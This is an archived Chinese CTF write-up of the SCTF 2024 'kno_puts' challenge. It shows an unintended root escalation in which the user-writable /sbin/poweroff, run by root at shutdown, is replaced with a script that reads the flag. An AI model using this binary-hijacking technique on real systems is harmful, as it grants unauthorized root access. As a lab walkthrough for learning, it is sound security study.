---
title: sctf2024 - kno_puts
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/10/21/kno_puts
published_at: '2024-10-21'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- shell jail
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:9cd33ede18796cfcaafd9310c789d2117a371b1d4d6952f2bd50009f9011eb2f
---

> **原文标题**：sctf2024 - kno_puts
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/10/21/kno_puts>
> **发布日期**：2024-10-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

文件系统权限没设置好，非预期了。root启动`init`脚本，随后以1000身份将shell暴露给用户，
在shell运行结束后执行`poweroff`。结果`poweroff`是可写的，将其替换为`cat /flag` 后`exit`就可以拿flag

```iseeu
...
chmod 400 flag
insmod /test.ko
mknod -m 666 /dev/ksctf c `grep ksctf /proc/devices | awk '{print $1;}'` 0
setsid /bin/cttyhack setuidgid 1000 /bin/sh
poweroff -d 600 -f
```

```iseeu
$ which poweroff
/sbin/poweroff
$ ls -ld sbin
drwxr-xr-x    2 1000     1000          1480 Sep 26 04:41 sbin
$ ls -l sbin/poweroff
lrwxrwxrwx    1 1000     1000            14 Sep 26 18:02 sbin/poweroff -> ../bin/busybox
$ rm sbin/poweroff
$ echo 'cat /flag' > /sbin/poweroff
$ chmod +x /sbin/poweroff
$ exit
```

![flag](./images/01.webp)

> 预期解好像考到缺页错误引发的暂停，有点超出我的知识范畴了

看到了qanux师傅的一题5解，吓了一跳，太强了Orz

## 参考

[一题多解 SCTF 2024 kno_puts revenge](https://qanux.github.io/2024/10/07/kno_puts/)
